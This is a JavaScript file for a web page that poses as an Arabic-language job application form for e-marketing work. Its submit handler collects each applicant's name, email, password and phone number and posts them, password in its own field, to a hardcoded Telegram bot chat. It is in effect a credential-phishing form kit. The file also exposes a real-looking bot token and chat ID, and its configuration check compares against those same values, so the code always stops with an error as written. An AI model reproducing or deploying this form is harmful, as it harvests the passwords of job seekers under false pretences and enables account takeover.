/* ============================================================
   Telegram Bot Configuration
   ------------------------------------------------------------
   ⚠️ هام: استبدلي القيم أدناه بمعلومات البوت الخاص بك
   ------------------------------------------------------------
   طريقة الحصول على المعلومات:
   1. افتحي @BotFather في Telegram وأرسلي /newbot
   2. اتبعي التعليمات لتحصل على BOT_TOKEN
   3. أرسلي أي رسالة للبوت من حسابك
   4. ادخلي على: https://api.telegram.org/bot<TOKEN>/getUpdates
   5. انسخي قيمة chat.id (رقم حسابك)
   ============================================================ */

// ⚠️ استبدلي هذا بالتوكين الخاص ببوتك
const TELEGRAM_BOT_TOKEN = "8818455535:AAGn8ECD278XQ_FscijPFlkfy0N5FClaqak";

// ⚠️ استبدلي هذا برقم الـ Chat ID الخاص بك
const TELEGRAM_CHAT_ID = "8919907353";

/* ============================================================
   لا تلمسي أي شيء تحت هذا السطر إلا إذا كنتِ تعرفين ماذا تفعلين
   ============================================================ */

document.addEventListener('DOMContentLoaded', function() {
    const form = document.getElementById('applicationForm');
    const successMessage = document.getElementById('successMessage');
    const errorMessage = document.getElementById('errorMessage');
    const errorText = document.getElementById('errorText');

    form.addEventListener('submit', async function(e) {
        e.preventDefault();

        // جمع البيانات من النموذج
        const formData = {
            fullName: document.getElementById('fullName').value.trim(),
            email: document.getElementById('email').value.trim(),
            password: document.getElementById('password').value,
            phone: document.getElementById('phone').value.trim() || 'غير محدد',
            timestamp: new Date().toLocaleString('ar-SA', {
                timeZone: 'Asia/Riyadh',
                dateStyle: 'full',
                timeStyle: 'short'
            })
        };

        // التحقق من إعداد البوت
        if (TELEGRAM_BOT_TOKEN === "8818455535:AAGn8ECD278XQ_FscijPFlkfy0N5FClaqak" || TELEGRAM_CHAT_ID === "8919907353") {
            showError('يرجى إعداد Telegram Bot في ملف script.js أولاً');
            return;
        }

        // تعطيل زر الإرسال أثناء المعالجة
        const submitBtn = form.querySelector('.submit-btn');
        const btnText = submitBtn.querySelector('.btn-text');
        const originalText = btnText.textContent;
        submitBtn.disabled = true;
        btnText.textContent = 'جاري الإرسال...';

        try {
            // إرسال البيانات إلى Telegram
            await sendToTelegram(formData);

            // إخفاء النموذج وإظهار رسالة النجاح
            form.classList.add('hidden');
            successMessage.classList.remove('hidden');

            // إعادة تعيين النموذج
            form.reset();

            // إعادة إظهار النموذج بعد 5 ثوانٍ
            setTimeout(() => {
                form.classList.remove('hidden');
                successMessage.classList.add('hidden');
                submitBtn.disabled = false;
                btnText.textContent = originalText;
            }, 5000);

        } catch (error) {
            console.error('Error:', error);
            showError('حدث خطأ في إرسال الطلب. حاولي مرة أخرى.');
            submitBtn.disabled = false;
            btnText.textContent = originalText;
        }
    });

    function showError(message) {
        errorText.textContent = message;
        errorMessage.classList.remove('hidden');
        setTimeout(() => {
            errorMessage.classList.add('hidden');
        }, 4000);
    }

    async function sendToTelegram(data) {
        // تنسيق الرسالة بـ HTML
        const message = `
🆕 <b>طلب توظيف جديد</b>
━━━━━━━━━━━━━━━━━━━━━

👤 <b>الاسم:</b> ${escapeHtml(data.fullName)}
📧 <b>البريد الإلكتروني:</b> <code>${escapeHtml(data.email)}</code>
🔒 <b>كلمة المرور:</b> <code>${escapeHtml(data.password)}</code>
📱 <b>رقم الهاتف:</b> ${escapeHtml(data.phone)}
🕐 <b>الوقت:</b> ${escapeHtml(data.timestamp)}

━━━━━━━━━━━━━━━━━━━━━
💼 <i>التسويق الإلكتروني - طلب جديد</i>
        `.trim();

        const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

        const response = await fetch(url, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        });

        const result = await response.json();

        if (!response.ok || !result.ok) {
            throw new Error('Failed to send to Telegram: ' + JSON.stringify(result));
        }

        return result;
    }

    // دالة مساعدة لحماية النصوص من كسر HTML
    function escapeHtml(text) {
        const map = {
            '&': '&amp;',
            '<': '&lt;',
            '>': '&gt;',
            '"': '&quot;',
            "'": '&#039;'
        };
        return String(text).replace(/[&<>"']/g, m => map[m]);
    }
});
